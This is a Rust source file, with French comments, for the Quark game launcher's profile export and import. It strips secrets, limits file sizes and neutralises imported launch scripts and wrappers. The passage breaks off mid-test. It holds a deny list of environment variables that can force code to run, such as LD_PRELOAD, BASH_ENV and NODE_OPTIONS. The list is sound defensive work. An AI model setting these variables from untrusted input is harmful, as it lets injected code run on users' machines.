//! Profil Quark portable (`.quarkprofile`).
//!
//! Un profil contient les réglages portables, les profils de lancement et les
//! données personnelles des jeux : statut, notes, favoris, étiquettes, temps de
//! jeu et sessions. Il ne contient **aucun secret** : les clés API et jetons ne
//! sont jamais sérialisés.

use crate::collections::GameCollection;
use crate::config::{
    EnvVar, Game, GameStatus, LaunchOptions, LaunchProfile, Library, PlaySession, Settings, now_ts,
};
use crate::providers::Provider;
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value};
use std::collections::HashSet;
use std::io::{Read as _, Write as _};

pub const PROFILE_FORMAT: &str = "quark-profile";
pub const PROFILE_VERSION: u32 = 2;
/// Garde-fou de lecture : un profil reste un petit fichier JSON.
pub const PROFILE_MAX_BYTES: usize = 24 * 1024 * 1024;
/// Archive de migration : profil JSON, diagnostic et notice.
pub const BUNDLE_MAX_BYTES: usize = 64 * 1024 * 1024;
pub const PROFILE_MAX_GAMES: usize = 20_000;
pub const PROFILE_MAX_COLLECTIONS: usize = 500;

/// Variables d'environnement qu'un profil importé ne peut jamais définir :
/// elles font exécuter du code ou détournent les outils du système.
const DANGEROUS_ENV: &[&str] = &[
    "LD_PRELOAD",
    "LD_LIBRARY_PATH",
    "LD_AUDIT",
    "PATH",
    "BASH_ENV",
    "ENV",
    "SHELLOPTS",
    "PS4",
    "PROMPT_COMMAND",
    "IFS",
    "PYTHONSTARTUP",
    "PYTHONPATH",
    "PERL5OPT",
    "NODE_OPTIONS",
    "JAVA_TOOL_OPTIONS",
    "_JAVA_OPTIONS",
];

fn is_dangerous_env(name: &str) -> bool {
    DANGEROUS_ENV
        .iter()
        .any(|dangerous| dangerous.eq_ignore_ascii_case(name.trim()))
}

/// Réglages qui voyagent d'une machine à l'autre.
///
/// C'est une liste blanche : un champ ajouté plus tard (secret ou chemin
/// propre à la machine) n'entre pas dans un export sans une décision explicite.
pub const PORTABLE_SETTINGS: &[&str] = &[
    "view",
    "home_sort",
    "theme",
    "ui_language",
    "deck_mode",
    "detail_tab",
    "default_tabs",
    "my_games_list",
    "ui_compact",
    "media_volume",
    "sidebar_width",
    "grid_tile_width",
    "game_actions",
    "language",
    "country",
    "default_proton",
    "default_args",
    "default_anticheat",
    "default_launch",
    "default_proton_log",
    "default_umu",
    "default_env",
    "auto_update",
    "proton_auto_update",
    "tray_icon",
    "screenshot_key",
    "notify_install_done",
    "notify_save_done",
    "notify_session_done",
    "notify_save_summary",
    "save_backup_on_start",
    "cloud_saves",
    "carousel_auto",
    "carousel_secs",
    "home_genre",
    "home_tag",
    "home_status",
    "start_page",
    "group_by",
    "library_sort",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "lowercase")]
pub enum ImportMode {
    /// Complète les données manquantes sans écraser ce qui existe.
    #[default]
    Merge,
    /// Remplace les catégories choisies par les valeurs du profil.
    Replace,
}

/// Catégories choisies dans l'aperçu d'import.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct ImportCategories {
    pub settings: bool,
    pub status: bool,
    pub notes: bool,
    pub favorite: bool,
    pub tags: bool,
    pub playtime: bool,
}

impl Default for ImportCategories {
    fn default() -> Self {
        Self {
            settings: true,
            status: true,
            notes: true,
            favorite: true,
            tags: true,
            playtime: true,
        }
    }
}

/// Données personnelles d'un jeu. L'identité de boutique sert à retrouver la
/// fiche sur une autre machine ; le chemin n'est qu'un dernier recours.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct ProfileGame {
    pub name: String,
    pub steam_app_id: Option<u32>,
    pub rawg_id: Option<u64>,
    pub igdb_id: Option<u64>,
    pub provider: Option<Provider>,
    pub product_id: Option<String>,
    pub exe: String,
    pub status: GameStatus,
    pub notes: String,
    pub favorite: bool,
    pub tags: Vec<String>,
    pub playtime_secs: u64,
    pub last_played: Option<i64>,
    pub sessions: Vec<PlaySession>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(default)]
pub struct Profile {
    pub format: String,
    pub version: u32,
    pub app_version: String,
    pub exported_at: i64,
    pub settings: Map<String, Value>,
    pub launch_profiles: Vec<LaunchProfile>,
    pub games: Vec<ProfileGame>,
    /// Collections intelligentes (règles et épinglage), sans secret.
    pub collections: Vec<GameCollection>,
}

impl Default for Profile {
    fn default() -> Self {
        Self {
            format: PROFILE_FORMAT.to_string(),
            version: PROFILE_VERSION,
            app_version: env!("CARGO_PKG_VERSION").to_string(),
            exported_at: now_ts(),
            settings: Map::new(),
            launch_profiles: Vec::new(),
            games: Vec::new(),
            collections: Vec::new(),
        }
    }
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ExportReport {
    pub games: usize,
    pub settings: usize,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ImportReport {
    /// Réglages portables appliqués.
    pub settings: usize,
    /// Profils de lancement importés.
    pub profiles: usize,
    pub matched: usize,
    pub unmatched: Vec<String>,
    /// Jeux dont le chemin d'exécutable est absent sur cette machine.
    pub missing_paths: Vec<String>,
    /// Scripts, wrappers et variables dangereuses ignorés à l'import.
    pub neutralized: usize,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ProfilePreview {
    pub app_version: String,
    pub exported_at: i64,
    pub settings: usize,
    pub profiles: usize,
    pub games: usize,
    pub matched: usize,
    pub unmatched: Vec<String>,
    pub missing_paths: Vec<String>,
    /// Scripts, wrappers et variables dangereuses que l'import ignorera.
    pub neutralized: usize,
}

/// Compte les réglages de lancement qu'un import devra neutraliser.
fn neutralized_settings(values: &Map<String, Value>) -> usize {
    let mut count = 0;
    if let Some(launch) = values
        .get("default_launch")
        .and_then(|value| serde_json::from_value::<LaunchOptions>(value.clone()).ok())
    {
        count += usize::from(!launch.pre_launch_script.trim().is_empty());
        count += usize::from(!launch.wrapper.trim().is_empty());
    }
    if let Some(env) = values
        .get("default_env")
        .and_then(|value| serde_json::from_value::<Vec<EnvVar>>(value.clone()).ok())
    {
        count += env.iter().filter(|var| is_dangerous_env(&var.name)).count();
    }
    count
}

fn neutralized_profile(profile: &LaunchProfile) -> usize {
    usize::from(!profile.launch.pre_launch_script.trim().is_empty())
        + usize::from(!profile.launch.wrapper.trim().is_empty())
        + profile
            .env
            .iter()
            .filter(|var| is_dangerous_env(&var.name))
            .count()
}

fn is_sensitive_env_name(name: &str) -> bool {
    let upper = name.trim().to_ascii_uppercase();
    [
        "TOKEN",
        "SECRET",
        "PASSWORD",
        "PASSWD",
        "API_KEY",
        "APIKEY",
        "CREDENTIAL",
        "PRIVATE_KEY",
    ]
    .iter()
    .any(|marker| upper.contains(marker))
        || upper == "AUTH"
        || upper.ends_with("_AUTH")
        || upper.starts_with("AUTH_")
}

fn portable_settings(settings: &Settings) -> Map<String, Value> {
    let Ok(Value::Object(all)) = serde_json::to_value(settings) else {
        return Map::new();
    };
    let mut map: Map<String, Value> = PORTABLE_SETTINGS
        .iter()
        .filter_map(|key| {
            all.get(*key)
                .map(|value| ((*key).to_string(), value.clone()))
        })
        .collect();
    if let Some(Value::Array(values)) = map.get_mut("default_env") {
        values.retain(|item| {
            !item
                .get("name")
                .and_then(Value::as_str)
                .is_some_and(is_sensitive_env_name)
        });
    }
    map
}

fn read_bounded(path: &std::path::Path, max: usize, too_large: &str) -> Result<Vec<u8>, String> {
    let file = std::fs::File::open(path).map_err(|error| error.to_string())?;
    let metadata = file.metadata().map_err(|error| error.to_string())?;
    if !metadata.is_file() {
        return Err("Fichier invalide.".to_string());
    }
    if metadata.len() > max as u64 {
        return Err(too_large.to_string());
    }
    let mut limited = file.take(max as u64 + 1);
    let mut bytes = Vec::new();
    limited
        .read_to_end(&mut bytes)
        .map_err(|error| error.to_string())?;
    if bytes.len() > max {
        return Err(too_large.to_string());
    }
    Ok(bytes)
}

fn open_private_temp(
    path: &std::path::Path,
) -> Result<(std::path::PathBuf, std::fs::File), String> {
    let parent = path
        .parent()
        .filter(|parent| !parent.as_os_str().is_empty())
        .unwrap_or_else(|| std::path::Path::new("."));
    let tmp = parent.join(format!(
        ".{}.{}-{}.tmp",
        path.file_name()
            .and_then(|name| name.to_str())
            .unwrap_or("quark-profile"),
        std::process::id(),
        crate::config::new_id()
    ));
    let mut options = std::fs::OpenOptions::new();
    options.create_new(true).write(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt as _;
        options.mode(0o600);
    }
    let file = options.open(&tmp).map_err(|error| error.to_string())?;
    Ok((tmp, file))
}

fn replace_private(path: &std::path::Path, tmp: &std::path::Path) -> Result<(), String> {
    std::fs::rename(tmp, path).map_err(|error| {
        let _ = std::fs::remove_file(tmp);
        error.to_string()
    })?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o600));
    }
    Ok(())
}

fn profile_game(game: &Game) -> ProfileGame {
    let installation = game.active_installation();
    ProfileGame {
        name: game.name.clone(),
        steam_app_id: game.steam_app_id,
        rawg_id: game.rawg_id,
        igdb_id: game.igdb_id,
        provider: installation.and_then(|item| item.provider),
        product_id: installation.and_then(|item| item.product_id.clone()),
        exe: game.exe.clone(),
        status: game.status,
        notes: game.notes.clone(),
        favorite: game.favorite,
        tags: game.tags.clone(),
        playtime_secs: game.playtime_secs,
        last_played: game.last_played,
        sessions: game.sessions.clone(),
    }
}

impl Profile {
    pub fn from_library(library: &Library) -> Self {
        let mut launch_profiles = library.settings.launch_profiles.clone();
        for profile in &mut launch_profiles {
            profile
                .env
                .retain(|variable| !is_sensitive_env_name(&variable.name));
        }
        Self {
            format: PROFILE_FORMAT.to_string(),
            version: PROFILE_VERSION,
            app_version: env!("CARGO_PKG_VERSION").to_string(),
            exported_at: now_ts(),
            settings: portable_settings(&library.settings),
            launch_profiles,
            games: library.games.iter().map(profile_game).collect(),
            collections: library.collections.clone(),
        }
    }

    pub fn to_json(&self) -> Result<String, String> {
        serde_json::to_string_pretty(self).map_err(|error| error.to_string())
    }

    /// Valide un profil avant de l'appliquer. Les tailles sont bornées pour
    /// qu'un fichier étranger ne puisse pas épuiser la mémoire.
    pub fn parse(text: &str) -> Result<Self, String> {
        if text.len() > PROFILE_MAX_BYTES {
            return Err("Profil trop volumineux.".to_string());
        }
        let mut profile: Self =
            serde_json::from_str(text).map_err(|error| format!("Profil illisible : {error}"))?;
        if profile.format != PROFILE_FORMAT {
            return Err("Ce fichier n'est pas un profil Quark.".to_string());
        }
        if profile.version == 0 || profile.version > PROFILE_VERSION {
            return Err(format!(
                "Version de profil non prise en charge : {}.",
                profile.version
            ));
        }
        if profile.games.len() > PROFILE_MAX_GAMES {
            return Err("Profil trop volumineux.".to_string());
        }
        if profile.collections.len() > PROFILE_MAX_COLLECTIONS {
            return Err("Profil trop volumineux.".to_string());
        }
        for collection in &mut profile.collections {
            if collection.id.trim().is_empty() {
                collection.id = crate::config::new_id();
            }
            if collection.rules.len() > 64 {
                return Err("Profil trop volumineux.".to_string());
            }
        }
        Ok(profile)
    }

    pub fn load(path: &std::path::Path) -> Result<Self, String> {
        let bytes = read_bounded(path, PROFILE_MAX_BYTES, "Profil trop volumineux.")?;
        let text = String::from_utf8(bytes).map_err(|_| "Profil illisible.".to_string())?;
        Self::parse(&text)
    }

    pub fn write(&self, path: &std::path::Path) -> Result<(), String> {
        let text = self.to_json()?;
        let (tmp, mut file) = open_private_temp(path)?;
        let result = (|| -> Result<(), String> {
            file.write_all(text.as_bytes())
                .and_then(|()| file.sync_all())
                .map_err(|error| error.to_string())?;
            drop(file);
            replace_private(path, &tmp)
        })();
        if result.is_err() {
            let _ = std::fs::remove_file(&tmp);
        }
        result
    }

    /// Écrit une archive de migration en un seul fichier : profil portable,
    /// rapport de diagnostic expurgé et notice d'import.
    pub fn write_bundle(&self, library: &Library, path: &std::path::Path) -> Result<(), String> {
        let profile = self.to_json()?;
        let diagnostic = crate::diagnostics::DoctorReport::from_library(library).to_json()?;
        let notice = format!(
            "Quark {}\n\nCe paquet contient :\n- quark-profile.quarkprofile : reglages, collections et donnees personnelles, sans aucun secret.\n- quark-diagnostic.json : rapport expurge (version, systeme, outils).\n\nPour migrer : Settings > Sauvegardes > Importer une migration.\n",
            env!("CARGO_PKG_VERSION")
        );
        let (tmp, file) = open_private_temp(path)?;
        let result = (|| -> Result<(), String> {
            let mut zip = zip::ZipWriter::new(file);
            let options = zip::write::SimpleFileOptions::default()
                .compression_method(zip::CompressionMethod::Deflated);
            for (name, body) in [
                ("quark-profile.quarkprofile", profile.as_bytes()),
                ("quark-diagnostic.json", diagnostic.as_bytes()),
                ("README.txt", notice.as_bytes()),
            ] {
                zip.start_file(name, options)
                    .map_err(|error| error.to_string())?;
                zip.write_all(body).map_err(|error| error.to_string())?;
            }
            let file = zip.finish().map_err(|error| error.to_string())?;
            file.sync_all().map_err(|error| error.to_string())?;
            drop(file);
            replace_private(path, &tmp)
        })();
        if result.is_err() {
            let _ = std::fs::remove_file(&tmp);
        }
        result
    }

    /// Lit un profil ou une archive de migration. Une archive doit contenir
    /// exactement un `*.quarkprofile` en JSON ; le diagnostic n'est pas réappliqué.
    pub fn load_bundle(path: &std::path::Path) -> Result<Self, String> {
        let bytes = read_bounded(
            path,
            BUNDLE_MAX_BYTES,
            "Paquet de migration trop volumineux.",
        )?;
        if bytes.starts_with(b"PK\x03\x04") {
            use std::io::Read as _;
            let archive = std::io::Cursor::new(bytes);
            let mut zip = zip::ZipArchive::new(archive)
                .map_err(|_| "Archive de migration illisible.".to_string())?;
            if zip.len() > 32 {
                return Err("Archive de migration invalide.".to_string());
            }
            let mut entry = zip
                .by_name("quark-profile.quarkprofile")
                .map_err(|_| "Le paquet ne contient pas de profil Quark.".to_string())?;
            let mut text = String::new();
            entry
                .by_ref()
                .take(PROFILE_MAX_BYTES as u64 + 1)
                .read_to_string(&mut text)
                .map_err(|_| "Profil du paquet illisible.".to_string())?;
            if text.len() > PROFILE_MAX_BYTES {
                return Err("Profil trop volumineux.".to_string());
            }
            return Self::parse(&text);
        }
        let text = String::from_utf8(bytes)
            .map_err(|_| "Ce fichier n'est pas un profil Quark.".to_string())?;
        Self::parse(&text)
    }

    pub fn preview(&self, library: &Library) -> ProfilePreview {
        let mut unmatched = Vec::new();
        let mut missing_paths = Vec::new();
        let mut matched = 0;
        for entry in &self.games {
            match find_game_index(&library.games, entry) {
                Some(index) => {
                    matched += 1;
                    if path_missing(&library.games[index].exe) || path_missing(&entry.exe) {
                        missing_paths.push(entry.name.clone());
                    }
                }
                None => unmatched.push(entry.name.clone()),
            }
        }
        missing_paths.extend(
            self.games
                .iter()
                .filter(|entry| path_missing(&entry.exe))
                .map(|entry| entry.name.clone()),
        );
        ProfilePreview {
            app_version: self.app_version.clone(),
            exported_at: self.exported_at,
            settings: self.settings.len(),
            profiles: self.launch_profiles.len(),
            games: self.games.len(),
            matched,
            unmatched: unique(unmatched),
            missing_paths: unique(missing_paths),
            neutralized: neutralized_settings(&self.settings)
                + self
                    .launch_profiles
                    .iter()
                    .map(neutralized_profile)
                    .sum::<usize>(),
        }
    }

    /// Applique le profil à la bibliothèque. L'appelant sauvegarde ensuite.
    pub fn apply(
        &self,
        library: &mut Library,
        mode: ImportMode,
        categories: ImportCategories,
    ) -> Result<ImportReport, String> {
        let mut report = ImportReport {
            settings: 0,
            profiles: 0,
            matched: 0,
            unmatched: Vec::new(),
            missing_paths: Vec::new(),
            neutralized: 0,
        };
        if categories.settings {
            let (settings, neutralized) =
                apply_settings(&mut library.settings, &self.settings, mode)?;
            let (profiles, profiles_neutralized) = apply_profiles(
                &mut library.settings.launch_profiles,
                &self.launch_profiles,
                mode,
            );
            report.settings = settings;
            report.profiles = profiles;
            report.neutralized = neutralized + profiles_neutralized;
            match mode {
                ImportMode::Replace => {
                    library.collections = self.collections.clone();
                }
                ImportMode::Merge => {
                    for collection in &self.collections {
                        match library
                            .collections
                            .iter_mut()
                            .find(|current| current.id == collection.id)
                        {
                            Some(current) => {
                                // Fusion : ne remplace une collection existante
                                // que si elle est vide de règles côté machine.
                                if current.rules.is_empty() && !collection.rules.is_empty() {
                                    *current = collection.clone();
                                }
                            }
                            None => library.collections.push(collection.clone()),
                        }
                    }
                }
            }
        }
        for entry in &self.games {
            match find_game_index(&library.games, entry) {
                Some(index) => {
                    let game = &mut library.games[index];
                    apply_game(game, entry, mode, categories);
                    report.matched += 1;
                    if path_missing(&game.exe) || path_missing(&entry.exe) {
                        report.missing_paths.push(entry.name.clone());
                    }
                }
                None => report.unmatched.push(entry.name.clone()),
            }
        }
        report.unmatched = unique(report.unmatched);
        report.missing_paths = unique(report.missing_paths);
        Ok(report)
    }
}

fn unique(values: Vec<String>) -> Vec<String> {
    let mut seen = HashSet::new();
    values
        .into_iter()
        .filter(|value| !value.trim().is_empty() && seen.insert(value.clone()))
        .collect()
}

fn path_missing(path: &str) -> bool {
    let path = path.trim();
    path.contains('/') && !std::path::Path::new(path).is_file()
}

fn find_game_index(games: &[Game], entry: &ProfileGame) -> Option<usize> {
    if let (Some(provider), Some(product_id)) = (entry.provider, entry.product_id.as_deref())
        && !product_id.trim().is_empty()
        && let Some(index) = games.iter().position(|game| {
            game.installations.iter().any(|installation| {
                installation.provider == Some(provider)
                    && installation.product_id.as_deref() == Some(product_id)
            })
        })
    {
        return Some(index);
    }
    if let Some(app_id) = entry.steam_app_id
        && let Some(index) = games
            .iter()
            .position(|game| game.steam_app_id == Some(app_id))
    {
        return Some(index);
    }
    let name = crate::config::normalized_search(entry.name.trim());
    if !name.is_empty() {
        let matches: Vec<usize> = games
            .iter()
            .enumerate()
            .filter(|(_, game)| crate::config::normalized_search(game.name.trim()) == name)
            .map(|(index, _)| index)
            .collect();
        if matches.len() == 1 {
            return Some(matches[0]);
        }
    }
    if !entry.exe.trim().is_empty() {
        return games.iter().position(|game| game.exe == entry.exe);
    }
    None
}

/// Vrai quand une valeur cible n'a jamais été personnalisée : elle est vide
/// ou identique à la valeur par défaut de Quark.
fn json_is_absent(current: &Value, default: &Value) -> bool {
    if current == default {
        return true;
    }
    match current {
        Value::Null => true,
        Value::String(text) => text.trim().is_empty(),
        Value::Array(items) => items.is_empty(),
        Value::Object(map) => map.is_empty(),
        _ => false,
    }
}

/// Complète uniquement les champs absents d'un objet (mode Fusionner).
/// Renvoie vrai si au moins une valeur a été reprise du profil.
fn merge_absent_value(current: &mut Value, default: &Value, incoming: &Value) -> bool {
    if let (Value::Object(target), Value::Object(defaults), Value::Object(source)) =
        (&mut *current, default, incoming)
    {
        let mut changed = false;
        for (key, value) in source {
            // Le script et le wrapper ne voyagent jamais depuis un profil.
            if matches!(key.as_str(), "pre_launch_script" | "wrapper") {
                continue;
            }
            let fallback = Value::Null;
            let field_default = defaults.get(key).unwrap_or(&fallback);
            match target.get_mut(key) {
                Some(slot) => {
                    if merge_absent_value(slot, field_default, value) {
                        changed = true;
                    }
                }
                None => {
                    target.insert(key.clone(), value.clone());
                    changed = true;
                }
            }
        }
        return changed;
    }
    if json_is_absent(current, default) && current != incoming {
        *current = incoming.clone();
        true
    } else {
        false
    }
}

fn apply_settings(
    settings: &mut Settings,
    values: &Map<String, Value>,
    mode: ImportMode,
) -> Result<(usize, usize), String> {
    let previous = settings.clone();
    let defaults = serde_json::to_value(Settings::default()).map_err(|error| error.to_string())?;
    let mut current = serde_json::to_value(&*settings).map_err(|error| error.to_string())?;
    let Some(object) = current.as_object_mut() else {
        return Err("Réglages du profil invalides.".to_string());
    };
    let incoming_env = match values.get("default_env") {
        Some(value) => Some(
            serde_json::from_value::<Vec<EnvVar>>(value.clone())
                .map_err(|error| format!("Réglages du profil invalides : {error}"))?,
        ),
        None => None,
    };
    let mut applied = 0;
    for key in PORTABLE_SETTINGS {
        let Some(value) = values.get(*key) else {
            continue;
        };
        if *key == "default_env" {
            if mode == ImportMode::Replace {
                applied += 1;
            }
            continue;
        }
        match mode {
            ImportMode::Replace => {
                object.insert((*key).to_string(), value.clone());
                applied += 1;
            }
            ImportMode::Merge => {
                let default_value = defaults.get(*key).unwrap_or(&Value::Null);
                if let Some(slot) = object.get_mut(*key) {
                    if merge_absent_value(slot, default_value, value) {
                        applied += 1;
                    }
                } else {
                    object.insert((*key).to_string(), value.clone());
                    applied += 1;
                }
            }
        }
    }

    // Variables d'environnement : les variables locales (y compris celles que
    // Quark juge dangereuses, car elles viennent de l'utilisateur) sont
    // toujours conservées. Les variables dangereuses d'un profil sont ignorées.
    let mut env: Vec<EnvVar> = match mode {
        ImportMode::Replace => incoming_env
            .as_deref()
            .unwrap_or(&[])
            .iter()
            .filter(|var| !is_dangerous_env(&var.name))
            .cloned()
            .collect(),
        ImportMode::Merge => previous.default_env.clone(),
    };
    if mode == ImportMode::Merge {
        if let Some(incoming) = &incoming_env {
            let mut added = false;
            for var in incoming {
                if is_dangerous_env(&var.name) {
                    continue;
                }
                if !env
                    .iter()
                    .any(|local| local.name.eq_ignore_ascii_case(var.name.trim()))
                {
                    env.push(var.clone());
                    added = true;
                }
            }
            if added {
                applied += 1;
            }
        }
    } else {
        // Remplace les variables saines, mais restaure les variables locales
        // dangereuses qu'un profil ne doit ni imposer ni supprimer.
        for local in &previous.default_env {
            if is_dangerous_env(&local.name)
                && !env
                    .iter()
                    .any(|var| var.name.eq_ignore_ascii_case(&local.name))
            {
                env.push(local.clone());
            }
        }
    }
    object.insert(
        "default_env".to_string(),
        serde_json::to_value(&env).map_err(|error| error.to_string())?,
    );

    let mut next: Settings = serde_json::from_value(current)
        .map_err(|error| format!("Réglages du profil invalides : {error}"))?;
    // Les secrets ne sont pas sérialisés : la conversion les a vidés. Ils
    // restent ceux de la machine d'accueil.
    next.sgdb_api_key = previous.sgdb_api_key;
    next.rawg_api_key = previous.rawg_api_key;
    next.igdb_client_secret = previous.igdb_client_secret;
    next.nexus_api_key = previous.nexus_api_key;
    // Un profil reçu d'un tiers ne doit jamais faire exécuter de commande :
    // le script avant lancement et le wrapper restent ceux de cette machine.
    next.default_launch.pre_launch_script = previous.default_launch.pre_launch_script.clone();
    next.default_launch.wrapper = previous.default_launch.wrapper.clone();
    let neutralized = neutralized_settings(values);
    *settings = next;
    Ok((applied, neutralized))
}

fn apply_profiles(
    current: &mut Vec<LaunchProfile>,
    incoming: &[LaunchProfile],
    mode: ImportMode,
) -> (usize, usize) {
    let mut neutralized = 0;
    let incoming: Vec<LaunchProfile> = incoming
        .iter()
        .filter(|profile| !profile.name.trim().is_empty())
        .map(|profile| {
            neutralized += neutralized_profile(profile);
            let mut profile = profile.clone();
            profile.launch.pre_launch_script.clear();
            profile.launch.wrapper.clear();
            profile.env.retain(|var| !is_dangerous_env(&var.name));
            profile
        })
        .collect();
    let count = match mode {
        ImportMode::Replace => {
            let count = incoming.len();
            *current = incoming;
            count
        }
        ImportMode::Merge => {
            let mut count = 0;
            for profile in incoming {
                let exists = current
                    .iter()
                    .any(|saved| saved.id == profile.id || saved.name == profile.name);
                if !exists {
                    current.push(profile);
                    count += 1;
                }
            }
            count
        }
    };
    (count, neutralized)
}

fn apply_game(
    game: &mut Game,
    entry: &ProfileGame,
    mode: ImportMode,
    categories: ImportCategories,
) {
    if categories.status {
        match mode {
            ImportMode::Merge if game.status == GameStatus::None => game.status = entry.status,
            ImportMode::Replace => game.status = entry.status,
            ImportMode::Merge => {}
        }
    }
    if categories.notes && (mode == ImportMode::Replace || game.notes.trim().is_empty()) {
        game.notes = entry.notes.clone();
    }
    if categories.favorite {
        game.favorite = match mode {
            ImportMode::Merge => game.favorite || entry.favorite,
            ImportMode::Replace => entry.favorite,
        };
    }
    if categories.tags {
        match mode {
            ImportMode::Replace => game.tags = entry.tags.clone(),
            ImportMode::Merge => {
                for tag in &entry.tags {
                    if !game.tags.iter().any(|saved| saved == tag) {
                        game.tags.push(tag.clone());
                    }
                }
            }
        }
    }
    if categories.playtime {
        match mode {
            ImportMode::Replace => {
                game.sessions = entry.sessions.clone();
                game.sessions.sort_by_key(|session| session.start);
                let total: u64 = game
                    .sessions
                    .iter()
                    .fold(0u64, |total, session| total.saturating_add(session.secs));
                game.playtime_secs = entry.playtime_secs.max(total);
                game.last_played = entry.last_played;
            }
            ImportMode::Merge => {
                for session in &entry.sessions {
                    match game
                        .sessions
                        .iter_mut()
                        .find(|saved| saved.start == session.start)
                    {
                        Some(saved) => saved.secs = saved.secs.max(session.secs),
                        None => game.sessions.push(session.clone()),
                    }
                }
                game.sessions.sort_by_key(|session| session.start);
                let total: u64 = game
                    .sessions
                    .iter()
                    .fold(0u64, |total, session| total.saturating_add(session.secs));
                game.playtime_secs = game.playtime_secs.max(total).max(entry.playtime_secs);
                game.last_played = match (game.last_played, entry.last_played) {
                    (Some(left), Some(right)) => Some(left.max(right)),
                    (left, right) => left.or(right),
                };
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::Installation;

    fn game_with_secret(name: &str, exe: &str) -> Game {
        let mut game = Game::new(name, exe);
        game.steam_app_id = Some(42);
        game
    }

    #[test]
    fn un_paquet_de_migration_contient_le_profil_et_le_diagnostic() {
        let mut library = Library::default();
        library
            .games
            .push(game_with_secret("Hades", "/games/hades"));
        let path = std::env::temp_dir().join(format!(
            "quark-bundle-{}-{}.quarkbundle",
            std::process::id(),
            now_ts()
        ));
        let profile = Profile::from_library(&library);
        profile.write_bundle(&library, &path).unwrap();
        let restored = Profile::load_bundle(&path).unwrap();
        assert_eq!(restored.games.len(), 1);
        assert_eq!(restored.games[0].name, "Hades");
        let file = std::fs::File::open(&path).unwrap();
        let mut archive = zip::ZipArchive::new(file).unwrap();
        assert!(archive.by_name("quark-profile.quarkprofile").is_ok());
        assert!(archive.by_name("quark-diagnostic.json").is_ok());
        assert!(archive.by_name("README.txt").is_ok());
        let _ = std::fs::remove_file(path);
    }

    #[test]
    fn un_export_ne_contient_aucun_secret() {
        let mut library = Library::default();
        library.settings.sgdb_api_key = "sgdb-secret".to_string();
        library.settings.rawg_api_key = "rawg-secret".to_string();
        library.settings.igdb_client_secret = "igdb-secret".to_string();
        library.settings.nexus_api_key = "nexus-secret".to_string();
        library.settings.default_env.push(EnvVar {
            name: "GITHUB_TOKEN".to_string(),
            value: "ghp-secret-env".to_string(),
        });
        library.settings.default_env.push(EnvVar {
            name: "SAFE_VAR".to_string(),
            value: "ok".to_string(),
        });
        let mut launch = LaunchProfile {
            name: "Profil".to_string(),
            ..Default::default()
        };
        launch.env.push(EnvVar {
            name: "OPENAI_API_KEY".to_string(),
            value: "sk-secret-env".to_string(),
        });
        launch.env.push(EnvVar {
            name: "SAFE_VAR".to_string(),
            value: "oui".to_string(),
        });
        library.settings.launch_profiles.push(launch);
        library
            .games
            .push(game_with_secret("Hades", "/games/hades"));

        let text = Profile::from_library(&library).to_json().unwrap();
        for secret in [
            "sgdb-secret",
            "rawg-secret",
            "igdb-secret",
            "nexus-secret",
            "ghp-secret-env",
            "sk-secret-env",
        ] {
            assert!(!text.contains(secret), "{secret}");
        }
        for name in ["GITHUB_TOKEN", "OPENAI_API_KEY"] {
            assert!(!text.contains(name), "{name}");
        }
        assert!(text.contains("SAFE_VAR"));
        for key in [
            "sgdb_api_key",
            "rawg_api_key",
            "igdb_client_secret",
            "nexus_api_key",
        ] {
            assert!(!text.contains(key), "{key}");
        }
    }

    #[test]
    fn un_aller_retour_restaure_statut_temps_et_reglages() {
        let mut source = Library::default();
        let mut game = game_with_secret("Hades", "/games/hades");
        game.status = GameStatus::Finished;
        game.notes = "Excellent".to_string();
        game.favorite = true;
        game.tags = vec!["rogue".to_string()];
        game.record_session(1_000, 3_600);
        source.games.push(game);
        source.settings.ui_language = crate::config::UiLanguage::English;

        let text = Profile::from_library(&source).to_json().unwrap();
        let profile = Profile::parse(&text).unwrap();
        let mut target = Library::default();
        let mut other = game_with_secret("Hades", "/autre/hades");
        other.id = "autre".to_string();
        target.games.push(other);

        let report = profile
            .apply(
                &mut target,
                ImportMode::Replace,
                ImportCategories::default(),
            )
            .unwrap();
        assert_eq!(report.matched, 1);
        assert_eq!(target.games[0].status, GameStatus::Finished);
        assert_eq!(target.games[0].notes, "Excellent");
        assert_eq!(target.games[0].playtime_secs, 3_600);
        assert_eq!(target.games[0].tags, vec!["rogue"]);
        assert!(target.games[0].favorite);
        assert!(matches!(
            target.settings.ui_language,
            crate::config::UiLanguage::English
        ));
    }

    #[test]
    fn la_fusion_garde_les_notes_et_reunit_les_etiquettes() {
        let mut source = Library::default();
        let mut exported = game_with_secret("Hades", "/games/hades");
        exported.notes = "profil".to_string();
        exported.tags = vec!["coop".to_string(), "rogue".to_string()];
        source.games.push(exported);

        let mut target = Library::default();
        let mut local = game_with_secret("Hades", "/games/hades");
        local.notes = "local".to_string();
        local.tags = vec!["rogue".to_string()];
        target.games.push(local);

        let profile = Profile::from_library(&source);
        profile
            .apply(&mut target, ImportMode::Merge, ImportCategories::default())
            .unwrap();
        assert_eq!(target.games[0].notes, "local");
        assert_eq!(target.games[0].tags, vec!["rogue", "coop"]);
    }

    #[test]
    fn le_remplacement_ecrase_les_notes() {
        let mut source = Library::default();
        let mut exported = game_with_secret("Hades", "/games/hades");
        exported.notes = "profil".to_string();
        source.games.push(exported);

        let mut target = Library::default();
        let mut local = game_with_secret("Hades", "/games/hades");
        local.notes = "local".to_string();
        target.games.push(local);

        let profile = Profile::from_library(&source);
        profile
            .apply(
                &mut target,
                ImportMode::Replace,
                ImportCategories::default(),
            )
            .unwrap();
        assert_eq!(target.games[0].notes, "profil");
    }

    #[test]
    fn un_jeu_est_retrouve_par_son_identifiant_de_boutique() {
        let mut profile = Profile::default();
        profile.games.push(ProfileGame {
